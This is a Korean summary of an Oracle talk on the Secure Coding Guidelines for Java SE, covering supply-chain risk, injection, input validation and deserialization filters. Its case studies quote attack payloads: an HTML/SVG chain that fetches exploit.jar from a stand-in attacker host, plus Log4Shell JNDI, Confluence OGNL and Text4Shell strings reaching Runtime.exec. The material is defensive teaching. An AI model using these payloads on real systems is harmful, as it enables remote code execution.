---
index: 7
id: -AjYEYmRLmQ
title: "Java Secure Coding Guidelines"
title_ko: "Java 보안 코딩 가이드라인"
speakers: ["Andrew Gross (Oracle)"]
type: talk
category: security
tags: ["Secure Coding Guidelines", "Supply Chain", "Injection", "Input Validation", "Serialization Filter", "Log4Shell", "SDLC"]
tldr: "Oracle Java 취약점 팀 리드가 Secure Coding Guidelines for Java SE의 구성과 최근 변경점을 소개하고, 서드파티 코드·인젝션·입력 검증·직렬화 영역의 가이드라인을 Log4Shell, XZ 백도어, Cobalt Strike RCE 등 실제 사례와 JDK 역직렬화 필터 사용법으로 풀어낸 세션."
---

## 개요

Andrew Gross는 Oracle Java Platform Group에서 Java 취약점 팀(Java Vulnerability Team)을 이끈다. 이 세션은 Oracle이 공개하는 문서 "Secure Coding Guidelines for Java SE"를 소개하고, 그중 몇 개 장을 골라 실제 취약점 사례와 함께 설명한다. 발표 순서는 취약점과 보안 코딩의 개념, 가이드라인 문서 개요, 가이드라인별 예시다.

핵심 메시지는 세 가지다. 보안 코딩 관행으로 취약점을 없애고 영향을 최소화할 것, 개발 생명주기(SDLC) 전체에서 보안을 고려할 것, 그리고 Java에 특화된 내용을 담은 이 가이드라인을 따를 것. 사례로는 Log4j, XZ Utils, npm 공급망 사고, Cobalt Strike의 Swing·Batik 연쇄 RCE, Confluence OGNL 인젝션, Apache Commons Text "Text4Shell", 그리고 최근의 역직렬화 CVE들이 등장한다.

## 취약점이란 무엇이고 어디서 생기는가 [00:55]

슬라이드는 RFC 4949(Internet Security Glossary, Version 2)의 정의를 인용한다. 취약점은 "시스템의 보안 정책을 위반하는 데 악용될 수 있는 결함 또는 약점"이다. 기능 결함과 달리 보안 속성을 깨뜨리는 결함이다. 개인 식별 정보 DB에 누군가 들어올 수 있게 하는 것, 웹사이트를 통해 로컬 코드를 실행할 수 있게 하는 것이 그 예다. 결과는 사업 중단, 데이터 탈취, 고객 데이터의 무결성 훼손까지 이어질 수 있다.

개발 과정의 단계마다 취약점이 생기는 전형적인 원인이 있다.

![개발 단계별로 취약점이 생기는 원인](../slides/07_-AjYEYmRLmQ/00m55s.jpg)

| 단계 | 취약점 원인 |
|---|---|
| Design / Architecture | 잘못된 가정, 빠진 보안 메커니즘(예: 꼭 암호화해야 할 것을 암호화하지 않음) |
| Implementation | 안전하지 않은 프로그래밍 관행(버퍼 오버플로처럼 데이터가 가서는 안 될 곳에 들어가는 문제) |
| Integration / Test | 설정 오류, 취약한 서드파티 코드 |
| Deployment / Release | 서드파티 패치 누락 |

설정 측면에서 Gross는 위험한 기능이 기본적으로 꺼져 있는지 확인해야 한다고 강조한다. 최종적으로 필요한 것만 켜져 있어야 하고, 불필요한 기능을 켜 두면 문제가 있을지도 모르는 코드를 의도하지 않은 방식으로 노출하는 창문을 열어 두는 셈이다. 모두가 여러 서드파티 라이브러리를 쓰므로 이를 추적하고 패치하는 일도 필수다.

### 취약점의 비용 [03:05]

비용은 세 갈래다.

- Remediation: 취약점이 보고되면 엔지니어가 원래 일을 멈추고 분석·수정한 뒤 전체 개발 주기(빌드, 릴리스)를 다시 거쳐야 한다. 고객이 100명, 1,000명, 10,000명이면 업데이트가 퍼지는 데도 시간이 걸린다. 늦게 발견할수록 비싸다. 아키텍처 단계에서는 종이 위 메모 몇 줄이지만, 릴리스 후에는 수천 고객을 업데이트해야 한다.
- Intermediate Response: 수정본이 나오기 전의 완화책(기능 끄기, 포트 차단), 이상 탐지, 그리고 무엇이 영향을 받았는지 파악하는 사고 대응.
- Damage to reputation: 나쁜 PR과 법적 책임. Gross는 EU에서 소프트웨어 판매 기업에 책임을 되돌리는 입법이 논의되고 있다고 언급한다. 면책 조항으로 빠져나갈 수 없고, 회사가 적절한 보안 메커니즘과 프로세스를 갖춰야 한다는 방향이다.

## SDLC 전반의 보안 코딩 [04:40]

보안은 생명주기 전체에서 고려해야 한다.

![개발 단계별 보안 활동](../slides/07_-AjYEYmRLmQ/04m40s.jpg)

- Security Training(상시): 모든 개발자가 코드를 보고 취약점을 찾아낼 필요는 없지만, "여기는 문제가 될 수 있는 영역이다, 위험할 수 있는 API를 쓰고 있다"고 알아차리고 선배에게 도움을 청할 수 있어야 한다.
- Design / Architecture: Threat modeling(어떤 문제가 예상되는가, 어떤 서비스인가, 데이터는 어디서 와서 어디로 가는가)과 Misuse case(로그인한 내부 사용자가 다른 고객 데이터에 접근하는 경우, 외부 공격자가 웹사이트로 침입해 데이터를 빼 가는 고전적 경우).
- Implementation: 시니어 개발자의 수동 코드 리뷰, 정적 분석(버퍼에 복사하면서 크기 계산이 틀렸거나 경계 검사가 없는 곳, 두 문자열을 합쳐 버퍼 크기를 넘기는 곳 등을 찾아낸다).
- Integration / Test: dependency checker, 정적 분석, 런타임 테스트, 그리고 negative testing. 개발과 테스트는 보통 "예상된 사용에서 제대로 동작하는가"에 집중하기 때문에 그 밖의 입력은 고려되지 않는다.
- Deployment / Release: 취약점 스캐닝(바이러스가 릴리스에 섞이지 않도록), WAF 같은 모니터링, 의존성 패치, 취약점 대응. 배포 후 취약점이 나오면 무엇을 할지 계획이 있어야 한다. 중요한 서비스면 내릴 수도, 아니면 패치하거나 기능을 끌 수도 있다. 새벽 2시에 전화를 받고 나서 고민할 일이 아니다.

## 보안 코딩 자료와 가이드라인의 성격 [07:30]

잘 알려진 자료는 다음과 같다.

- Secure Coding Guidelines for Java SE: 온라인 공개(Java Security Resource Center에 등재)
- Carnegie Mellon SEI CERT 자료: SEI CERT Oracle Secure Coding Standard for Java(책 + 위키), Java Coding Guidelines 책
- 취약점 목록: OWASP Top Ten, SANS Top 25 Software Errors, MITRE CWE

Oracle 가이드라인은 이들을 복제하려는 것이 아니다 [08:00].

| What's Covered | What's Not Covered | Uses |
|---|---|---|
| 일반 보안 코딩 가이드라인을 Java에 적용하는 방법 | 포괄적인 일반 보안 코딩 가이드가 아님 | 교육·훈련 |
| Java에 고유하거나 특히 관련 있는 가이드라인 | 프로그래밍 튜토리얼이 아님 | 개발과 버그 수정 시 참고 자료 |
| | 보안 소프트웨어가 아니라 소프트웨어 보안에 초점 | |

내부 교육에 쓸 때 서비스 거부(DoS) 같은 일반 주제도 인식 차원에서 다루지만, 그 이상의 Java 특화 지침이 핵심이다.

### 문서 구성과 최근 변경 [08:35]

현재 문서 버전은 11.0(2025년 6월 갱신)이며 주소는 `www.oracle.com/java/technologies/javase/seccodeguide.html`이다.

![Secure Coding Guidelines for Java SE 문서 목차](../slides/07_-AjYEYmRLmQ/08m35s.jpg)

목차는 Introduction, 0 Fundamentals, 1 Denial of Service, 2 Confidential Information, 3 Injection and Inclusion, 4 Accessibility and Extensibility, 5 Input Validation, 6 Mutability, 7 Object Construction, 8 Serialization and Deserialization, 9 Access Control, Conclusion, References, Appendix A: Defensive use of the JNI로 이루어진다. 발표에서는 이 중 Fundamentals, Injection and Inclusion, Input Validation, Serialization을 다룬다.

문서는 실제로 문제가 많이 보이는 영역과 플랫폼의 새 기능을 따라 갱신된다 [08:40].

- 추가된 내용: XML 처리, 이미지 처리, 리소스 검사, 해시 키, sealed class, 모듈.
- JEP 486(Permanently Disable the Security Manager) 반영: Security Manager 관련 내용을 제거하거나 뒤쪽 장으로 옮겼고, 표현과 예제를 일반화했으며, 각 섹션 도입부와 각 가이드라인 시작 부분에 안내 문구를 넣었다. Security Manager를 아직 쓰는 이전 릴리스 사용자를 위한 지침은 남아 있지만 점점 덜 중요해지고 있다.

## 0장 Fundamentals [09:45]

| # | 가이드라인 |
|---|---|
| 0 | Prefer to have obviously no flaws rather than no obvious flaws |
| 1 | Design APIs to avoid security concerns |
| 2 | Avoid duplication |
| 3 | Restrict privileges |
| 4 | Establish trust boundaries |
| 5 | Minimize the number of security checks |
| 6 | Encapsulate methods, fields and classes to coherent sets of behavior |
| 7 | Document security-related information |
| 8 | Secure third-party code |

0번 "명백한 결함이 없는 것보다 결함이 없음이 명백한 것을 택하라"에 대해 Gross는 실제 일화를 든다. 정적 분석 도구 보고를 개발자에게 넘겼더니 "한 시간 동안 살펴봤는데 이 메서드를 부르는 모든 곳에서 먼저 크기를 검사하니 문제없다"는 답이 돌아왔다. 오늘은 안전하지만, 그걸 확인하는 데 한 시간이 걸렸다는 것은 명백하지 않다는 뜻이다. 검사를 한곳에 모아 두면 문제가 없음을 즉시 알 수 있다. 내일 어떤 코드가 추가될지 모르고, "호출자가 반드시 먼저 검사해야 한다"는 암묵적 계약이 문서화되어 있지 않으면 언젠가 누군가 그 계약을 모른 채 호출하게 된다.

### FUNDAMENTALS-8: 서드파티 코드 보안 [11:15]

최근 서드파티 코드 문제가 훨씬 커졌기 때문에 8번을 자세히 다룬다. 내부 보안 개발 관행을 지켜도 서드파티 코드는 취약점을 들여올 수 있다.

![FUNDAMENTALS-8: Patching, Security Best-Practices, Tracking](../slides/07_-AjYEYmRLmQ/11m15s.jpg)

- Patching: 보안 패치를 적용한다. 서드파티 취약점은 정기적으로 보고되므로 릴리스 주기에 맞춰 따라가야 하며, 내부 제품이라면 벤더가 같은 수준으로 신경 쓰지 않을 수 있으니 직접 지켜봐야 한다. 번들·이름이 바뀐 코드(shading), 간접 의존성, AI 이름을 경계하고 자동화 도구를 활용한다.
  - Shading: 일부 라이브러리는 특정 버전을 자기 JAR에 넣어 배포한다. API가 변하지 않으니 편하지만, 이는 "폭탄을 건네준 것"과 같다. 원본에서 고친 취약점이 그들의 패키지 안에 숨어 남는다.
  - 간접 의존성: 서드파티가 의존하는 4차 의존성까지, 빌드 시스템이 눈치채지 못하게 끌어오는 것까지 트리 끝까지 파악해야 한다.
  - AI 이름 [12:29]: LLM으로 코드를 생성하면 실재하지 않는 패키지 이름을 만들어 내기도 한다. 예전에 Wells Fargo의 L을 하나 더하거나 빼는 식의 DNS typosquatting처럼, 공격자는 환각된 패키지 이름을 패키지 저장소에 실제로 등록한다. 빌드하는 사람은 그 이름의 패키지가 있으니 맞는 것이라 여기지만, 의도한 패키지를 바탕으로 하되 이롭지 않은 "추가 기능"이 들어 있다.
- Security Best-Practices: 라이브러리와 프레임워크의 보안 모델을 이해한다. 프레임워크는 호출 전 특정 검사를 하라는 식의 규칙을 기대할 수 있다. 설정 옵션도 많으므로 쓰지 않는 옵션은 꺼 둔다.
- Tracking: 업데이트와 지원 여부를 확인하고, 관련 보안 "state-of-the-art"를 주기적으로 검토하며, 사고를 모니터링한다. Apache 보안 공지 같은 1차 자료와 CNET, Slashdot, The Register 같은 공개 매체를 활용할 수 있다.

### 주요 사례 [14:40]

![FUNDAMENTALS-8 사례: Log4j, XZ Utils, npm](../slides/07_-AjYEYmRLmQ/14m40s.jpg)

- 2021 Log4j RCE: Sonatype 집계에 따르면 2025년 Log4j 다운로드의 약 13%(약 4천만 건)가 여전히 취약한 버전이었다. 4년이 지난 뒤다. 상당수가 개인 프로젝트일 수도 있지만, 그만큼 다운로드되면 누군가는 기대와 다른 것을 받고 있다.
- 2024 XZ Utils 백도어: 한 사람이 2년에 걸쳐 커뮤니티에 파고들어 많은 변경을 기여했다. 파트타임으로 일하던 메인테이너가 따라가지 못하자 압박해 공동 메인테이너가 되었고, 그 직후 테스트와 보안 검사를 끄고 암호화된 페이로드를 넣었다. sshd에 백도어를 심으려는 수년간의 표적 공격이었고, 널리 퍼지기 전에 우연히 발견되었다.
- 2025 npm 패키지 침해: 메인테이너들이 키와 저장소 접근을 노린 피싱을 당했다. npm 패키지는 주당 수십억 다운로드가 일어나므로 소수만 침해되어도 많은 사람이 검사 없이 의존하게 된다.

## 3장 Injection and Inclusion [16:55]

| # | 가이드라인 |
|---|---|
| 1 | Generate valid formatting |
| 2 | Avoid dynamic SQL |
| 3 | XML and HTML generation requires care |
| 4 | Avoid any untrusted data on the command line |
| 5 | Restrict XML inclusion |
| 6 | Care with BMP files |
| 7 | Disable HTML display in Swing components |
| 8 | Take care interpreting untrusted code |
| 9 | Prevent injection of exceptional floating point values |

여러 곳에서 온 데이터를 다른 무언가에 끼워 넣을 때의 문제다. SQL 인젝션은 오래된 공격으로, 1995년쯤에는 사용자 이름에 `*`만 넣어도 SQL 쿼리의 와일드카드가 되어 DB 전체가 나오기도 했다. 같은 원리가 지금 XML과 HTML에도 적용된다. 입력을 HTML에 넣는데 입력에 HTML 태그가 들어 있으면 예상하지 못한 것이 표시되고, XML 문서의 구조 자체가 바뀐다.

### 사례: Cobalt Strike RCE (CVE-2022-39197 / CVE-2022-42948) [17:55]

Cobalt Strike는 레드팀과 연구자를 위한 "adversary simulation tool"이자 command-and-control 프레임워크다. 레드팀이 기계에 침투하면 agent(implant)를 심고, UI에서 연결된 기계들을 보며 명령과 스크립트를 보내 조직 내부로 더 침투한다. 매우 편리해서 침투 테스터와 범죄자 모두 쓴다.

문제는 침해된 클라이언트 기계에서 돌아오는 데이터를 제대로 처리하지 않고 운영자의 UI에 그대로 넣었다는 점이다. CVE-2022-39197은 implant를 UI에 등록할 때의 Cross-site Scripting 취약점이다. 클라이언트가 Swing을 쓰기 때문에 UI 컴포넌트 안에서 HTML이 렌더링될 수 있었다. CVE-2022-42948은 추가 공격 경로를 다뤘다.

공격 흐름은 다음과 같다 [19:15]. 먼저 주입된 HTML이 `object` 태그로 Apache Batik(약 23개 라이브러리 모음 중 벡터 그래픽 부분)의 SVG 캔버스를 띄우고 원격 SVG를 불러온다.

```html
<html><object classid="org.apache.batik.swing.JSVGCanvas"><param
name="URI" value="http://[attacker]/1.svg"></object>
```

Batik은 SVG가 Java 코드를 참조하도록 허용한다. SVG는 그림만 그린다고 생각하기 쉽지만, 코드를 로드하는 기능이 추가되어 있었다.

```xml
<svg xmlns="http://www.w3.org/2000/svg"
xmlns:xlink="http://www.w3.org/1999/xlink" version="1.0">
<script type="application/java-archive"
xlink:href="http://[attacker]/exploit.jar"/>
</svg>
```

결국 외부 SVG가 로드되고, 그 SVG가 JAR를 가리키고, JAR가 실행된다. 입력을 제대로 정제하지 않은 데서 시작해, Swing이 기본으로 HTML을 렌더링하는 기능과 Batik이 코드를 로드·실행하는 기능처럼 서로 무관한 부가 기능들을 연결하는 경로를 찾아내면 "갑자기 모든 것이 무너진다." 이 사건으로 네 개의 취약점이 등록·수정되었다 [21:00].

| Software | ID | Fix Description |
|---|---|---|
| Cobalt Strike | CVE-2022-39197 | implant 정보 검증 |
| Cobalt Strike | CVE-2022-42948 | 다른 필드·컴포넌트에 대한 추가 검증 |
| Batik | CVE-2022-41704 | "Block loading jars by default to avoid running untrusted code" |
| Batik | CVE-2022-42890 | "Restrict what java classes can be run thru JavaScript" |

### INJECT-8: 신뢰할 수 없는 코드 해석에 주의 [21:15]

![INJECT-8: 식별과 위험 대응](../slides/07_-AjYEYmRLmQ/21m15s.jpg)

- 식별: 데이터가 코드로 해석되는가, API 사용이 코드 실행으로 이어질 수 있는가.
- 위험 대응: 해당 API를 쓰지 않거나 더 안전한 대안을 고려한다. API 기능이나 실행 환경을 제한한다. 입력을 검증한다.

데이터를 API에 넘길 때는 API가 그 데이터로 무엇을 하는지 알아야 한다. XML이나 HTML이라면 올바르게 인코딩하는 방법이 있다. 데이터를 커맨드라인에 넣는다면(그러지 않길 바라지만) 처리해야 할 메타 문자가 잔뜩 있다. 요즘은 더 어렵다. 라이브러리가 작은 기능으로 시작해 몇 년에 걸쳐 기능이 쌓이고, 아무도 쓰지 않지만 꺼지지 않은 채 잠재된 기능이 함정이 된다.

### INJECT-8 주요 사례 [22:20]

- Apache Log4j "Log4Shell"(CVE-2021-44228 등): Log4j는 로그 메시지 안의 치환을 능동적으로 해석했다. 원래 의도는 애플리케이션 메시지 부분에서 쓰는 것이었지만, Log4j는 메타 명령이 원시 데이터(예: 파싱에 실패해 디버깅용으로 남긴 URL) 어디에 묻혀 있든 상관하지 않았다. `${jndi:ldap://server/…}`가 포함된 로그 항목은 JNDI 조회를 일으켰다. 수정: 메시지 lookup 제거(및 기타 변경). 안전하게 다룰 방법을 찾지 못해 결국 기능 자체를 없앴다.
- Confluence OGNL 인젝션(CVE-2022-26134, CVE-2021-26084): Object Graph Navigation Language로 URL 한가운데 Java 문장을 넣으면 해석되었다. `getRuntime()` 후 `exec`를 호출해 기계에서 명령을 실행할 수 있었다.

  ```text
  https://.../%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28...29%7D
  ```

  수정: 번역을 수행하는 메서드에 "namespace"를 넘기지 않고, 안전하지 않은 표현식을 필터링.
- Apache Commons Text "Text4Shell"(CVE-2022-42889): Log4j와 매우 비슷하게, 문자열 치환 시 Java 메서드를 호출하고 그 결과를 끼워 넣을 수 있었다.

  ```java
  StringSubstitutor s = StringSubstitutor.createInterpolator();
  s.replace("${script:javascript:java.lang.Runtime.getRuntime().exec(...)}");
  ```

  수정: 문제 있는 interpolator("dns", "script", "url")를 기본으로 비활성화.

세 사례 모두 어떤 상황에서는 편리한 기능이었지만 `Runtime.exec`에 닿을 수 있게 되는 순간 의도와 전혀 다른 일이 벌어졌다.

## 5장 Input Validation [24:35]

| # | 가이드라인 |
|---|---|
| 1 | Validate inputs |
| 2 | Validate output from untrusted objects as input |
| 3 | Define wrappers around native methods |
| 4 | Verify API behavior related to input validation |

### INPUT-1과 INPUT-4 [25:15]

INPUT-1(입력 검증):

- 신뢰할 수 없는 입력을 쓰지 않거나, 쓰기 전에 검증한다.
- 노출을 줄이기 위해 일찍 검증하는 것을 고려한다.
- 사용 직전에 검증한다.

URL 파라미터 같은 입력이 들어올 때 무엇을 기대하는지 어느 정도 알고 있으니, 그 시점에 할 수 있는 검증과 제한은 하는 게 좋다. 하지만 들어온 입력은 대여섯 곳에서 쓰일 수 있다. 한 곳에서는 XML 검증·인코딩이, 다른 곳에서는 URL 처리가, 또 다른 곳에서는 SQL 파라미터 처리가 필요하다. 데이터를 실제로 쓰는 시점에 기대하는 바를 가장 잘 알기 때문에, 사용 지점 가까이에서 반드시 다시 검증해야 한다.

INPUT-4(입력 검증과 관련된 API 동작 확인):

- 문서와 테스트로 API의 검증 동작을 확인한다.
- 원래 입력이 아니라 생성·반환된 객체를 사용한다.
- 필요하면 추가 검증을 한다.
- API, 라이브러리, 구현 간의 불일치를 조심한다. 같은 문자열을 줘도 다른 구현은 약간 다르게 해석할 수 있다.

### INPUT-4 예시: URL [26:10]

```java
String allowedDomain = ".java.com";
String inputUrl = "https://www.oracle.com\\www.java.com";
String host = new URL(inputUrl).getHost();
if (host.endsWith(allowedDomain)){

    // Load URL using third-party
    // Web client library
    loadWithWebLibrary(inputUrl);
}
```

입력 URL을 `URL` 객체로 파싱해 호스트를 얻고, 그 호스트가 `java.com` 도메인에 속하는지 확인한 뒤 서드파티 웹 라이브러리로 로드하는 코드다. 슬라이드가 지적하는 문제는 세 가지다.

1. API 동작을 확인해야 한다. 일부 웹 라이브러리와 브라우저는 `\`를 `/`로 바꾼다. 그러면 이 URL은 `www.oracle.com`으로 향한다.
2. 코드가 원래 입력을 사용한다. 검증은 `URL` 클래스의 파싱 결과로 했는데 로드는 원본 문자열 `inputUrl`로 한다. 라이브러리가 전혀 다르게 파싱하면 검증이 무의미해진다.
3. API·라이브러리 간 불일치가 있다. JDK는 현재 이 입력에 예외를 던지지만, 서드파티 라이브러리가 같은 동작을 할지는 알 수 없다. 동작을 추적하고 기대와 맞는지 확인할 방법이 있어야 한다.

## 8장 Serialization and Deserialization [28:25]

| # | 가이드라인 |
|---|---|
| 1 | Avoid Serialization for security-sensitive classes |
| 2 | Guard data during Serialization |
| 3 | View deserialization the same as object construction |
| 4 | Duplicate the security-related checks performed in a class during serialization and deserialization |
| 5 | ~~Understand security permissions given to serialization and deserialization~~ (Security Manager 비활성화로 삭선 처리) |
| 6 | Filter Untrusted Serial Data |

직렬화는 오랫동안 문제의 원천이었다. 사용이 줄고 있기를 바라지만, Java 직렬화뿐 아니라 다른 여러 직렬화 라이브러리도 Java 직렬화와 비슷한(꼭 같지는 않은) 문제를 겪었다. 본질적으로 일부 방식은 객체를 재생성하고, 그 과정에서 코드가 실행된다. 미리 검증하지 않았다면 신뢰할 수 없는 데이터를 넣었을 때 무슨 일이 일어날지 알 수 없다.

### 최근 역직렬화 취약점 [29:10]

NVD에 올라온 최근 사례들이다. 오래전부터 알려진 문제인데도 여전히 애플리케이션에서 나타난다.

| CVE | 제품 |
|---|---|
| CVE-2025-42944, CVE-2025-42963, CVE-2025-42966, CVE-2025-43708 | SAP NetWeaver (최고 CVSS 10.0) |
| CVE-2025-20275, CVE-2025-20276 | Cisco Unified Contact Center Express (Unified CCX) |
| CVE-2024-53673 | HPE Remote Insight Support |
| CVE-2024-3967 | OpenText NetIQ iManager |
| CVE-2024-28988 | SolarWinds Web Help Desk |
| … | 다른 종류의 역직렬화를 포함해 훨씬 많은 사례 |

그래서 아키텍처와 설계 단계에서부터 이를 인지해야 한다. 아키텍트가 모를 수 있으니 각 단계에서 보안·취약점 팀과 대화하라는 것이 Gross의 조언이다.

### SERIAL-6: 신뢰할 수 없는 직렬화 데이터 필터링 [29:50]

직렬화를 꼭 써야 한다면 JDK가 들어오는 데이터를 검증하는 방법을 여러 가지 제공한다. 슬라이드 예제의 출처는 `docs.oracle.com/en/java/javase/25/core/serialization-filtering1.html`이다.

```properties
# Example: Filter specified as security property in java.security
# Filter based on package/class names
jdk.serialFilter=!example.somepackage.SomeClass;example.somepackage.*;!*
```

```text
# Example: Filter specified on command-line as system property, JVM-wide filter
# Filter for resource limits
java -Djdk.serialFilter=maxarray=100000;maxdepth=20;maxrefs=500 com.example.test.Application
```

```java
// Example: Custom filter for individual stream
// Filter specified as a method
try (ObjectInputStream ois = new ObjectInputStream(is)) {
    ois.setObjectInputFilter(FilterClass::dateTimeFilter);
    return (LocalDateTime) ois.readObject();
} catch (…) {…}
```

세 방식의 적용 범위가 다르다 [30:17].

- `java.security` 파일의 보안 속성: 그 호스트에서 실행되는 모든 VM에 적용된다.
- 커맨드라인 시스템 속성: 단일 VM 전체에 적용된다.
- 메서드로 지정하는 필터: 역직렬화하는 각 지점마다 적용한다.

대부분의 애플리케이션은 여러 위치에서 서로 다른 객체 그래프를 역직렬화하고, 각 지점에서 어떤 모양의 데이터가 와야 하는지 안다. 그래서 지점별로 기대하는 것을 지정하면, 기능적으로는 잘못된 메시지 타입을 한참 뒤의 오류가 아니라 그 자리에서 잡을 수 있고, 공격자가 악성 데이터를 보내도 기대한 객체 그래프가 아님을 즉시 알 수 있다.

첫 번째 예는 와일드카드로 패키지·클래스를 차단·허용하는 방식이다 [31:19]. `example.somepackage.SomeClass`를 명시적으로 제외하고, 나머지 `example.somepackage.*`는 허용하며, 끝의 `!*`로 그 밖의 모든 것을 거부한다. 이렇게 해당 시점에 쓸 수 있는 클래스를 통제하고 필요한 범위로 넓혀 간다. 실제 역직렬화되는 것을 관찰만 하며 데이터를 모아 이를 바탕으로 필터를 구성하는 모드도 있다.

두 번째 예는 자원 한도다. 할당할 수 있는 배열 크기를 제한해 누군가 2^32 − 1 크기의 배열을 보내 무작정 할당하게 만드는 것을 막는다. 객체 그래프의 최대 깊이와 참조 개수도 제한한다. 역직렬화될 데이터 주위에 울타리를 둘러 문제가 생겨도 영향을 제한하는 것이다. 세 번째 예처럼 필터 클래스를 써서 각 지점에서 필요한 검사를 구체적으로 적용할 수도 있다.

## 정리와 핵심 요점 [32:23]

Gross는 "나쁜 사람과 나쁜 일이 많다"는 현실에서 출발해 세 가지를 권한다.

![Takeaways](../slides/07_-AjYEYmRLmQ/33m05s.jpg)

- 보안 코딩 관행을 적용해 취약점을 없애고 영향을 최소화한다. defense in depth 관점에서 외부에서 직접 접근할 수 없는 취약점이라도, 공격자가 시스템에 조금이라도 들어오면 그것을 발판 삼아 다른 곳으로 건너갈 수 있다. 오늘 밖에서 못 들어온다고 해도 들어왔을 때 멀리 가지 못하도록 모든 단계에서 최대한 철저해야 한다.
- SDLC 전체에서 보안을 고려한다. 제품 설계 이전, 무엇을 고려하고 무엇을 보호할지 아는 단계부터 이후의 모든 프로세스와 절차까지 이어져야 한다.
- Secure Coding Guidelines for Java SE를 따른다. Java에 특화된 유용한 내용이 많고, Java 애플리케이션이 아니더라도 보안 코딩 관행을 적용하는 것이 최선이다.

발표 후 질문을 받겠다고 했지만 영상에는 Q&A가 담겨 있지 않다.

## 정리

- 취약점은 설계(잘못된 가정, 보안 메커니즘 누락)부터 배포(서드파티 패치 누락)까지 모든 단계에서 생기고, 늦게 발견할수록 수정·대응·평판 비용이 커진다. threat modeling, 코드 리뷰, 정적 분석, negative testing, 취약점 대응 계획을 단계별로 배치한다.
- 서드파티 코드는 shading으로 숨은 옛 버전, 간접 의존성, LLM이 환각한 패키지 이름을 노린 공격까지 추적해야 한다. Log4j는 사고 4년 뒤에도 다운로드의 약 13%가 취약 버전이었다.
- 데이터가 코드로 해석될 수 있는 API(Log4j lookup, OGNL, Commons Text interpolator, Swing HTML 렌더링, Batik의 JAR 로딩)는 피하거나 기능을 제한하고 입력을 검증한다. 쓰지 않는 기능은 꺼 둔다.
- 입력은 일찍 한 번, 그리고 실제로 쓰기 직전에 다시 검증한다. 검증은 파싱된 객체로 했는데 사용은 원본 문자열로 하면 라이브러리 간 해석 차이(예: `\`를 `/`로 변환)로 검증이 우회된다.
- 직렬화는 가능하면 피하고, 써야 한다면 `jdk.serialFilter`(java.security 또는 `-D` 시스템 속성)와 스트림별 `ObjectInputStream.setObjectInputFilter`로 허용 클래스와 `maxarray`/`maxdepth`/`maxrefs` 한도를 지정한다.
- 가이드라인 문서(버전 11.0, 2025년 6월)는 JEP 486에 맞춰 Security Manager 내용을 정리하고 XML, 이미지 처리, sealed class, 모듈 등의 내용을 보강했으니 교육과 코드 리뷰 참고 자료로 활용한다.
